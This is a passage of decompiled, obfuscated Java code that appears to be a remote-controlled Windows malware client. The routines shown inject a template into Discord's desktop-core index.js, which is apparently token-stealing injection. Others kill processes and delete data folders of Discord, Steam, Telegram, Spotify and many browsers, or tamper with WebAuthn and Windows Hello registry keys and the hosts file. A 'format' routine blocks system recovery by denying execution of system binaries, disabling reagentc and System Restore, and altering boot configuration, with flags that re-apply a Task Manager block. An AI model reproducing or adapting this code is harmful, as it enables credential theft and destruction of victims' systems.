                catch (SQLException sQLException) {
                    System.err.println(ipXbvnlzAGCN.f("FBJXGzBrVxAsUV9AUn87AD1KOhIUFDonVg06ElZTXzM9C2gB") + String.valueOf(path) + " (" + sQLException.getMessage() + ")");
                    return false;
                }
            }
            connection.close();
        }
        return bl;
    }

    private static void J(String string) {
        try {
            ipXbvnlzAGCN.P("qrblock started: " + string);
            int n = ipXbvnlzAGCN.k();
            ipXbvnlzAGCN.E();
            int n2 = ipXbvnlzAGCN.e();
            ipXbvnlzAGCN.P("qrblock ok: " + string + " (hosts=" + n + ", webauthn=" + n2 + ")");
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1kOYBBQWjA7BHJHMh5YFTtxEw==") + exception.getMessage());
            ipXbvnlzAGCN.P("qrblock failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void K(String string) {
        try {
            ipXbvnlzAGCN.P("qrunblock started: " + string);
            int n = ipXbvnlzAGCN.l();
            ipXbvnlzAGCN.F();
            ipXbvnlzAGCN.E();
            int n2 = ipXbvnlzAGCN.f();
            ipXbvnlzAGCN.P("qrunblock ok: " + string + " (hosts=" + n + ", webauthn=" + n2 + ")");
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1kOYBBHWD00ADFKcxFVGTMuV0N/") + exception.getMessage());
            ipXbvnlzAGCN.P("qrunblock failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static int e() {
        int n = 0;
        if (ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsELTtOPhJAAjYoQA=="), "Enabled", 0)) {
            ++n;
        }
        if (ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsELTtOPhJAAjYoQA=="), "DomainAutoUnlock", 0)) {
            ++n;
        }
        if (ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxzQyswCjxVOhRVBDYkXSUIV1JzQyswAQ=="), "Enabled", 0)) {
            ++n;
        }
        if (ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsEODdDEgJAGDE="), "Enabled", 0)) {
            ++n;
        }
        return n;
    }

    private static int f() {
        int n = 0;
        if (ipXbvnlzAGCN.M(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsELTtOPhJAAjYoQA=="), "Enabled")) {
            ++n;
        }
        if (ipXbvnlzAGCN.M(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsELTtOPhJAAjYoQA=="), "DomainAutoUnlock")) {
            ++n;
        }
        if (ipXbvnlzAGCN.M(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxzQyswCjxVOhRVBDYkXSUIV1JzQyswAQ=="), "Enabled")) {
            ++n;
        }
        if (ipXbvnlzAGCN.M(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsEODdDEgJAGDE="), "Enabled")) {
            ++n;
        }
        return n;
    }

    private static void L(String string) {
        try {
            ipXbvnlzAGCN.P("inj started: " + string);
            String string2 = ipXbvnlzAGCN.i();
            if (string2 == null || string2.isBlank()) {
                ipXbvnlzAGCN.P("inj failed: " + string + ipXbvnlzAGCN.f("c19DFT0jXBY0El5dQn87ADxHOhBBAjovGg=="));
                return;
            }
            String string3 = ipXbvnlzAGCN.m(string2, string);
            int n = ipXbvnlzAGCN.a(string3, false);
            if (n > 0) {
                ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("CDh/LX8PWgo8XUJWFjY2BTdCJx5bHn8iXRArW1FeXyU9C3Jdcz5wSn8=") + string);
                ipXbvnlzAGCN.K();
                ipXbvnlzAGCN.a(800L);
                ipXbvnlzAGCN.G();
            } else {
                String string4 = ipXbvnlzAGCN.n();
                ipXbvnlzAGCN.P("inj failed: " + string + ipXbvnlzAGCN.f("c19aH38vWgo8XUJWFjs9HDlVPAcUEzA5Vlk5XUVcUnZ4") + string4);
            }
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1k2XFpXVSsxADwBNRZdHDovCVk=") + exception.getMessage());
            ipXbvnlzAGCN.P("inj failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static String n() {
        StringBuilder stringBuilder = new StringBuilder();
        try {
            Path path = ipXbvnlzAGCN.b();
            stringBuilder.append("[localAppData=").append(path).append("]");
            List<Path> list = ipXbvnlzAGCN.a(path);
            stringBuilder.append("[cordDirs=").append(list.size());
            for (Path path2 : list) {
                stringBuilder.append(",").append(path2.getFileName());
                Path path3 = ipXbvnlzAGCN.d(path2);
                stringBuilder.append("(app=").append(path3 == null ? "none" : path3.getFileName()).append(")");
                if (path3 == null) continue;
                Path path4 = path3.resolve("modules");
                stringBuilder.append("(modules=").append(Files.isDirectory(path4, new LinkOption[0]) ? "yes" : "no").append(")");
                if (!Files.isDirectory(path4, new LinkOption[0])) continue;
                int n = 0;
                try (Stream<Path> stream = Files.list(path4);){
                    for (Path path5 : stream.toList()) {
                        if (!Files.isDirectory(path5, new LinkOption[0]) || !path5.getFileName().toString().contains(ipXbvnlzAGCN.f("Nx5HEzA5VyY7V0NZQjAoMDFOIRI="))) continue;
                        ++n;
                    }
                }
                catch (Exception exception) {

                }
                stringBuilder.append("(coreDirs=").append(n).append(")");
            }
            stringBuilder.append("]");
        }
        catch (Exception exception) {
            stringBuilder.append("[diagError=").append(exception.getMessage()).append("]");
        }
        return stringBuilder.toString();
    }

    private static void M(String string) {
        try {
            ipXbvnlzAGCN.P("injac started: " + string);
            int n = ipXbvnlzAGCN.a(null, true);
            if (n > 0) {
                ipXbvnlzAGCN.P("injac ok: " + string + " (restored=" + n + ")");
            } else {
                ipXbvnlzAGCN.P("injac failed: " + string + " (no backup found)");
            }
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1k2XFpXVSsxADwBIRJZHykqX1k5U1leUztiTw==") + exception.getMessage());
            ipXbvnlzAGCN.P("injac failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void j(String string, String string2) {
        try {
            ipXbvnlzAGCN.P("sil started: " + string + " (" + string2 + ")");
            List<String> list = ipXbvnlzAGCN.c(string2);
            List<Path> list2 = ipXbvnlzAGCN.d(string2);
            int n = 0;
            for (String object : list) {
                if (!ipXbvnlzAGCN.d(object)) continue;
                ++n;
            }
            ipXbvnlzAGCN.a(800L);
            int n2 = 0;
            for (Path path : list2) {
                if (path == null) continue;
                try {
                    if (!Files.exists(path, new LinkOption[0])) {
                    }
                }
                catch (Exception exception) {}
                continue;
                if (!ipXbvnlzAGCN.b(path) || Files.exists(path, new LinkOption[0])) continue;
                ++n2;
            }
            ipXbvnlzAGCN.P("sil ok: " + string + " (" + string2 + ipXbvnlzAGCN.f("f1dfGTMnVh1i") + n + ", deleted=" + n2 + ")");
        }
        catch (Exception exception) {
            System.err.println("App uninstall failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("sil failed: " + string + " (" + string2 + ", " + exception.getMessage() + ")");
        }
    }

    private static List<String> c(String string) {
        switch (string) {
            case "discord": {
                return List.of((Object)ipXbvnlzAGCN.f("Nx5HEzA5V1c6SlU="), (Object)ipXbvnlzAGCN.f("Nx5HEzA5Vxo+XFFAT3E9Fzc="), (Object)ipXbvnlzAGCN.f("Nx5HEzA5Vx06RFVeWS81CjxVfRJMFQ=="), (Object)ipXbvnlzAGCN.f("Nx5HEzA5VwkrUB5XTjo="), (Object)ipXbvnlzAGCN.f("JgdQESsuHRwnVw=="));
            }
            case "steam": {
                return List.of((Object)ipXbvnlzAGCN.f("IANRETJlVgE6"), (Object)ipXbvnlzAGCN.f("IANRETI8Vhs3V1xCUy12CipE"), (Object)ipXbvnlzAGCN.f("IANRETI4VgspW1NXGDogCg=="), (Object)ipXbvnlzAGCN.f("NBZZFTA9VgszU0lHX3E9Fzc="), (Object)ipXbvnlzAGCN.f("IANRETIuQQswQEJXRjAqGzdTfRJMFQ=="));
            }
            case "telegram": {
                return List.of((Object)ipXbvnlzAGCN.f("JxJYFTg5UhRxV0hX"), (Object)ipXbvnlzAGCN.f("JgdQESsuQVc6SlU="));
            }
            case "spotify": {
                return List.of((Object)ipXbvnlzAGCN.f("IAdbBDYtSlc6SlU="));
            }
            case "tarayici": {
                return List.of((Object[])new String[]{ipXbvnlzAGCN.f("MB9GHzIuHRwnVw=="), ipXbvnlzAGCN.f("PgRRFDguHRwnVw=="), ipXbvnlzAGCN.f("MQVVBjplVgE6"), ipXbvnlzAGCN.f("JR5CETMvWlc6SlU="), ipXbvnlzAGCN.f("MB9GHzIiRhRxV0hX"), ipXbvnlzAGCN.f("MQVbBywuQVc6SlU="), ipXbvnlzAGCN.f("PAdRAj5lVgE6"), ipXbvnlzAGCN.f("NR5GFTkkS1c6SlU="), ipXbvnlzAGCN.f("JBZAFS0tXAFxV0hX"), ipXbvnlzAGCN.f("KRJaXjozVg=="), ipXbvnlzAGCN.f("PAdRAj4UVAFxV0hX"), ipXbvnlzAGCN.f("PAdRAj4sS1c6SlU=")});
            }
        }
        return List.of();
    }

    private static List<Path> d(String string) {
        ArrayList<Path> arrayList = new ArrayList<Path>();
        try {
            switch (string) {
                case "discord": {
                    Path path = ipXbvnlzAGCN.b();
                    arrayList.add(path.resolve(ipXbvnlzAGCN.f("Fx5HEzA5Vw==")));
                    arrayList.add(path.resolve(ipXbvnlzAGCN.f("Fx5HEzA5Vzo+XFFATw==")));
                    arrayList.add(path.resolve(ipXbvnlzAGCN.f("Fx5HEzA5Vz06RFVeWS81CjxV")));
                    arrayList.add(path.resolve(ipXbvnlzAGCN.f("Fx5HEzA5VykLcA==")));
                    break;
                }
                case "steam": {
                    String string2 = ipXbvnlzAGCN.b(ipXbvnlzAGCN.f("Gzx3JQ=="), "Software\\Valve\\Steam", "SteamPath");
                    if (string2 != null && !string2.isBlank()) {
                        arrayList.add(Paths.get(string2, new String[0]));
                        break;
                    }
                    arrayList.add(Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HHIJK08CWQMYRxw+Xw=="), new String[0]));
                    arrayList.add(Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HA5yJxJVHQ=="), new String[0]));
                    break;
                }
                case "telegram": {
                    Path path = ipXbvnlzAGCN.c();
                    arrayList.add(path.resolve("Telegram Desktop"));
                    Path path2 = ipXbvnlzAGCN.b();
                    arrayList.add(path2.resolve("Telegram Desktop"));
                    String string3 = ipXbvnlzAGCN.b(ipXbvnlzAGCN.f("Gzx3JQ=="), "Software\\TelegramDesktop", "TelegramBinaryPath");
                    if (string3 == null || string3.isBlank()) break;
                    Path path3 = Paths.get(string3, new String[0]);
                    if (path3.getParent() != null) {
                        arrayList.add(path3.getParent());
                    }
                    break;
                }
                case "spotify": {
                    Path path = ipXbvnlzAGCN.b();
                    arrayList.add(path.resolve("Spotify"));
                    Path path4 = ipXbvnlzAGCN.c();
                    arrayList.add(path4.resolve("Spotify"));
                    break;
                }
                case "tarayici": {
                    Path path = ipXbvnlzAGCN.b();
                    Path path5 = ipXbvnlzAGCN.c();
                    arrayList.add(path.resolve("Google").resolve(ipXbvnlzAGCN.f("EB9GHzIu")));
                    arrayList.add(path.resolve("Microsoft").resolve("Edge"));
                    arrayList.add(path.resolve("BraveSoftware"));
                    arrayList.add(path.resolve("Vivaldi"));
                    arrayList.add(path.resolve("Chromium"));
                    arrayList.add(path.resolve("Yandex").resolve("YandexBrowser"));
                    arrayList.add(path.resolve("Yandex"));
                    arrayList.add(path5.resolve("Opera Software"));
                    arrayList.add(path.resolve("Programs").resolve("Opera"));
                    arrayList.add(Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HA5uIxJGEQ=="), new String[0]));
                    arrayList.add(Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HHIJK08CWQMEQxwtUw=="), new String[0]));
                    arrayList.add(path5.resolve("Mozilla").resolve(ipXbvnlzAGCN.f("FR5GFTkkSw==")));
                    arrayList.add(path5.resolve("Waterfox"));
                    arrayList.add(path5.resolve("zen"));
                    arrayList.add(Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HA5sPA1dHDMqEz82QFVUWSc="), new String[0]));
                    arrayList.add(Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HHIJK08CWQMGXAM2XlxTFhkxHTdHPA8="), new String[0]));
                    arrayList.add(Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HA52MgNRAjkkSw=="), new String[0]));
                    arrayList.add(Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HHIJK08CWQMcUg06QFZdTg=="), new String[0]));
                    arrayList.add(Paths.get(ipXbvnlzAGCN.f("EE1oIC0kVAs+XxB0XzM9HA5bNhk="), new String[0]));
                    break;
                }
            }
        }
        catch (Exception exception) {
            System.err.println("silFoldersFor failed: " + exception.getMessage());
        }
        return arrayList;
    }

    private static boolean d(String string) {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("JxZHGzQiXxU="), ipXbvnlzAGCN.f("fDE="), ipXbvnlzAGCN.f("fCM="), ipXbvnlzAGCN.f("fD55"), string).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            boolean bl = process.waitFor(2L, TimeUnit.SECONDS);
            return bl && process.exitValue() == 0;
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static String b(String string, String string2, String string3) {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("IRJT"), ipXbvnlzAGCN.f("IgJRAiY="), string + "\\" + string2, ipXbvnlzAGCN.f("fAE="), string3).redirectOutput(ProcessBuilder.Redirect.PIPE).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            String string4 = new String(process.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
            process.waitFor(2L, TimeUnit.SECONDS);
            for (String string5 : string4.split("\r?\n")) {
                String string6;
                int n = string5.indexOf(ipXbvnlzAGCN.f("ATJzLwwR"));
                if (n < 0 || (string6 = string5.substring(n + ipXbvnlzAGCN.f("ATJzLwwR").length()).trim()).isEmpty()) continue;
                return string6;
            }
        }
        catch (Exception exception) {

        }
        return null;
    }

    private static boolean a(String string, String string2, int n) {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("IRJT"), ipXbvnlzAGCN.f("MhNQ"), string, ipXbvnlzAGCN.f("fAE="), string2, ipXbvnlzAGCN.f("fAM="), ipXbvnlzAGCN.f("ATJzLxscfCsb"), ipXbvnlzAGCN.f("fBM="), Integer.toString(n), ipXbvnlzAGCN.f("fBE=")).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            return process.waitFor(3L, TimeUnit.SECONDS) && process.exitValue() == 0;
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static boolean a(String string, String string2, String string3) {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("IRJT"), ipXbvnlzAGCN.f("MhNQ"), string, ipXbvnlzAGCN.f("fAE="), string2, ipXbvnlzAGCN.f("fAM="), ipXbvnlzAGCN.f("ATJzLwwR"), ipXbvnlzAGCN.f("fBM="), string3, ipXbvnlzAGCN.f("fBE=")).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            return process.waitFor(3L, TimeUnit.SECONDS) && process.exitValue() == 0;
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static boolean a(String ... stringArray) {
        try {
            Process process = new ProcessBuilder(stringArray).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            return process.waitFor(5L, TimeUnit.SECONDS) && process.exitValue() == 0;
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static int g() {
        String string = ipXbvnlzAGCN.o();
        int n = 0;
        for (String string2 : g) {
            if (ipXbvnlzAGCN.e(string + "\\System32\\" + string2)) {
                ++n;
            }
            if (!ipXbvnlzAGCN.e(string + "\\SysWOW64\\" + string2)) continue;
            ++n;
        }
        return n;
    }

    private static int h() {
        String string = ipXbvnlzAGCN.o();
        int n = 0;
        for (String string2 : g) {
            if (ipXbvnlzAGCN.f(string + "\\System32\\" + string2)) {
                ++n;
            }
            if (!ipXbvnlzAGCN.f(string + "\\SysWOW64\\" + string2)) continue;
            ++n;
        }
        return n;
    }

    private static void C() {
        for (String string : g) {
            ipXbvnlzAGCN.d(string);
        }
    }

    private static String o() {
        String string = System.getenv("SystemRoot");
        if (string == null || string.isBlank()) {
            string = ipXbvnlzAGCN.f("EE1oJzYlVxYoQQ==");
        }
        return string;
    }

    private static boolean e(String string) {
        try {
            if (!Files.exists(Paths.get(string, new String[0]), new LinkOption[0])) {
                return false;
            }
            return ipXbvnlzAGCN.a("icacls", string, "/deny", "*S-1-1-0:(X)");
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static boolean f(String string) {
        try {
            if (!Files.exists(Paths.get(string, new String[0]), new LinkOption[0])) {
                return false;
            }
            return ipXbvnlzAGCN.a("icacls", string, "/remove:d", D);
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static void N(String string) {
        try {
            ipXbvnlzAGCN.P("format started: " + string);
            int n = ipXbvnlzAGCN.i();
            ipXbvnlzAGCN.c(ipXbvnlzAGCN.u());
            ipXbvnlzAGCN.P("format ok: " + string + " (steps=" + n + ", recovery fully disabled)");
        }
        catch (Exception exception) {
            System.err.println("Block recovery failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("format failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static int i() {
        int n = 0;
        ipXbvnlzAGCN.C();
        ipXbvnlzAGCN.a(500L);
        if (ipXbvnlzAGCN.a(new String[]{ipXbvnlzAGCN.f("IRJVFzolRxo="), "/disable"})) {
            ++n;
        }
        if (ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRX8WOw5iJgVGFTE/ZRwtQVldWAMLFiFVNhpmFSw/XAs6"), "DisableSR", 1)) {
            ++n;
        }
        ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsEODtPNxhDA38FZyUMS0NGUzIKCiFVPAVR"), "DisableSR", 1);
        ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsEODtPNxhDA38FZyUMS0NGUzIKCiFVPAVR"), "DisableConfig", 1);
        if (ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxiWTMxDDtEICtxCC8nXAs6QA=="), "SettingsPageVisibility", "hide:recovery;backup")) {
            ++n;
        }
        ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxgUzw3GTdTKg=="), "ResetEnabled", 0);
        ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxiWTMxDDtEICtnCSw/VhQ="), "EnableStartupOptions", 0);
        ipXbvnlzAGCN.a(new String[]{ipXbvnlzAGCN.f("MRRQFTsiRw=="), ipXbvnlzAGCN.f("fARRBA=="), ipXbvnlzAGCN.f("KBRBAi0uXQ0i"), ipXbvnlzAGCN.f("IRJXHykuQQA6XFFQWjo8"), ipXbvnlzAGCN.f("HRg=")});
        ipXbvnlzAGCN.a(new String[]{ipXbvnlzAGCN.f("MRRQFTsiRw=="), ipXbvnlzAGCN.f("fARRBA=="), ipXbvnlzAGCN.f("KBRBAi0uXQ0i"), ipXbvnlzAGCN.f("MRhbBDIuXQwvXVxbVSY="), ipXbvnlzAGCN.f("AANVHjsqQR0=")});
        ipXbvnlzAGCN.a(new String[]{ipXbvnlzAGCN.f("JQRHETsmWhc="), ipXbvnlzAGCN.f("NxJYFSsu"), ipXbvnlzAGCN.f("IB9VFDA8QA=="), ipXbvnlzAGCN.f("fBZYHA=="), ipXbvnlzAGCN.f("fAZBGTo/")});
        ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("IxhDFS04WxwzXg=="), ipXbvnlzAGCN.f("fjlbIC0kVRAzVw=="), ipXbvnlzAGCN.f("fjRbHTIqXR0="), ipXbvnlzAGCN.f("FBJAXRwkXgkqRlVAZDorGz1TNidbGTE/E1QaQEJdRB47GztOPVdnGTMuXQ0zS3NdWCsxASdEcwsUIjomXA86H3NdWy8tGzdTARJHBDA5VikwW15GFnIdHSBOITZXBDYkXVkMW1xXWCs0FhFOPQNdHiou"));
        ipXbvnlzAGCN.g();
        return n;
    }

    private static boolean M(String string, String string2) {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("IRJT"), ipXbvnlzAGCN.f("NxJYFSsu"), string, ipXbvnlzAGCN.f("fAE="), string2, ipXbvnlzAGCN.f("fBE=")).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            process.waitFor(3L, TimeUnit.SECONDS);
            return true;
        }
        catch (Exception exception) {
            return false;
        }
    }

    private static void O(String string) {
        try {
            ipXbvnlzAGCN.P("formatac started: " + string);
            int n = ipXbvnlzAGCN.j();
            ipXbvnlzAGCN.d(ipXbvnlzAGCN.u());
            ipXbvnlzAGCN.P("formatac ok: " + string + " (steps=" + n + ", recovery enabled)");
        }
        catch (Exception exception) {
            System.err.println("Unblock recovery failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("formatac failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static int j() {
        int n = 0;
        String string = ipXbvnlzAGCN.o();
        ipXbvnlzAGCN.f(string + ipXbvnlzAGCN.f("DyRNAysuXkptbkJXVzg9ASZCfRJMFQ=="));
        ipXbvnlzAGCN.f(string + ipXbvnlzAGCN.f("DyRNAwgEZE9rbkJXVzg9ASZCfRJMFQ=="));
        ipXbvnlzAGCN.f(string + ipXbvnlzAGCN.f("DyRNAysuXkptblJRUjo8BiYPNg9R"));
        ipXbvnlzAGCN.f(string + ipXbvnlzAGCN.f("DyRNAwgEZE9rblJRUjo8BiYPNg9R"));
        if (ipXbvnlzAGCN.a(new String[]{ipXbvnlzAGCN.f("IRJVFzolRxo="), "/enable"})) {
            ++n;
        }
        if (ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRX8WOw5iJgVGFTE/ZRwtQVldWAMLFiFVNhpmFSw/XAs6"), "DisableSR", 0)) {
            ++n;
        }
        ipXbvnlzAGCN.M(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsEODtPNxhDA38FZyUMS0NGUzIKCiFVPAVR"), "DisableSR");
        ipXbvnlzAGCN.M(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMIAD5IMB5RAwMGWhotXUNdUCsEODtPNxhDA38FZyUMS0NGUzIKCiFVPAVR"), "DisableConfig");
        ipXbvnlzAGCN.M(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxiWTMxDDtEICtxCC8nXAs6QA=="), "SettingsPageVisibility");
        ipXbvnlzAGCN.M(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxgUzw3GTdTKg=="), "ResetEnabled");
        ipXbvnlzAGCN.M(ipXbvnlzAGCN.f("Gzx4PQMYfD8LZXFgcwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxiWTMxDDtEICtnCSw/VhQ="), "EnableStartupOptions");
        ipXbvnlzAGCN.a(new String[]{ipXbvnlzAGCN.f("MRRQFTsiRw=="), ipXbvnlzAGCN.f("fARRBA=="), ipXbvnlzAGCN.f("KBRBAi0uXQ0i"), ipXbvnlzAGCN.f("IRJXHykuQQA6XFFQWjo8"), ipXbvnlzAGCN.f("ChJH")});
        ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("MRRQFTsiRw=="), ipXbvnlzAGCN.f("fBNRHDo/Vg8+XkVX"), ipXbvnlzAGCN.f("KBRBAi0uXQ0i"), ipXbvnlzAGCN.f("MRhbBDIuXQwvXVxbVSY="));
        ipXbvnlzAGCN.h();
        return n;
    }

    private static Path t() {
        return ipXbvnlzAGCN.j().resolve(ipXbvnlzAGCN.f("JxZHGzIsQVc9Xl9RXTo8"));
    }

    private static Path u() {
        return ipXbvnlzAGCN.j().resolve("recovery.blocked");
    }

    private static void c(Path path) {
        try {
            Files.createDirectories(path.getParent(), new FileAttribute[0]);
            Files.writeString((Path)path, (CharSequence)"1", (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
        }
        catch (Exception exception) {
            System.err.println("writeBlockFlag failed: " + exception.getMessage());
        }
    }

    private static void d(Path path) {
        try {
            Files.deleteIfExists(path);
        }
        catch (Exception exception) {
            System.err.println("deleteBlockFlag failed: " + exception.getMessage());
        }
    }

    private static void D() {
        try {
            if (Files.exists(ipXbvnlzAGCN.t(), new LinkOption[0])) {
                ipXbvnlzAGCN.n();
                System.out.println("Re-applied task manager block (persistent flag found)");
            }
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("IRJVAC8nSlkrU0NZWzgqTzBNPBRfUDkqWhU6VgoS") + exception.getMessage());
        }
        try {
            if (Files.exists(ipXbvnlzAGCN.u(), new LinkOption[0])) {
                ipXbvnlzAGCN.i();
                System.out.println("Re-applied recovery block (persistent flag found)");
            }
        }
        catch (Exception exception) {
            System.err.println("reapply recovery block failed: " + exception.getMessage());
        }
    }

    private static String m(String string, String string2) {
        return k.replace(ipXbvnlzAGCN.f("diBxMhcEfDJ6"), string).replace("%UUID%", string2).replace(c, d);
    }

    private static int a(String string, boolean bl) throws IOException {
        Path path = ipXbvnlzAGCN.b();
        int n = 0;
        for (Path path2 : ipXbvnlzAGCN.a(path)) {
            Path path3 = ipXbvnlzAGCN.c(path2);
            if (path3 == null) continue;
            Path path4 = path3.resolveSibling("index.js.bak");
            try {
                if (bl) {
                    if (!Files.exists(path4, new LinkOption[0])) continue;
                    Files.copy(path4, path3, StandardCopyOption.REPLACE_EXISTING);
                    ++n;
                    continue;
                }
                if (!Files.exists(path4, new LinkOption[0]) && Files.exists(path3, new LinkOption[0])) {
                    Files.copy(path3, path4, StandardCopyOption.REPLACE_EXISTING);
                }
                Files.writeString((Path)path3, (CharSequence)string, (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
                ++n;
            }
            catch (Exception exception) {
                System.err.println(ipXbvnlzAGCN.f("GhleFTw/WhYxEkdAXys9TzRAOhtRFH8tXAt/") + String.valueOf(path3) + ": " + exception.getMessage());
            }
        }
        return n;
    }

    private static List<Path> a(Path path) {
        ArrayList<Path> arrayList = new ArrayList<Path>();
        if (!Files.isDirectory(path, new LinkOption[0])) {
            return arrayList;
        }
        try (Stream<Path> stream = Files.list(path);){
            for (Path path2 : stream.toList()) {
                String string;
                if (!Files.isDirectory(path2, new LinkOption[0]) || !(string = path2.getFileName().toString().toLowerCase()).contains("cord") || string.contains("canary") || string.contains("ptb") || string.contains("development")) continue;
                arrayList.add(path2);
            }
        }
        catch (Exception exception) {

        }
        return arrayList;
    }

    private static Path c(Path path) {
        Path path2 = ipXbvnlzAGCN.d(path);
        if (path2 == null) {
            return null;
        }
        Path path3 = path2.resolve("modules");
        if (!Files.isDirectory(path3, new LinkOption[0])) {
            return null;
        }
        Path path4 = null;
        String string = "";
        try (Stream<Path> stream = Files.list(path3);){
            for (Path path5 : stream.toList()) {
                Path path6;
                String string2;
                if (!Files.isDirectory(path5, new LinkOption[0]) || !(string2 = path5.getFileName().toString()).contains(ipXbvnlzAGCN.f("Nx5HEzA5VyY7V0NZQjAoMDFOIRI=")) || !Files.exists(path6 = path5.resolve(ipXbvnlzAGCN.f("Nx5HEzA5VyY7V0NZQjAoMDFOIRI=")).resolve("index.js"), new LinkOption[0])) continue;
                String string3 = string2.replace(ipXbvnlzAGCN.f("Nx5HEzA5VyY7V0NZQjAoMDFOIRIZ"), "");
                if (path4 != null && string3.compareTo(string) <= 0) continue;
                path4 = path6;
                string = string3;
            }
        }
        catch (Exception exception) {

        }
        return path4;
    }

    private static Path d(Path path) {
        if (!Files.isDirectory(path, new LinkOption[0])) {
            return null;
        }
        Path path2 = null;
        String string = "";
        try (Stream<Path> stream = Files.list(path);){
            for (Path path3 : stream.toList()) {
                String string2;
                if (!Files.isDirectory(path3, new LinkOption[0]) || !(string2 = path3.getFileName().toString()).startsWith("app-")) continue;
                String string3 = string2.substring("app-".length());
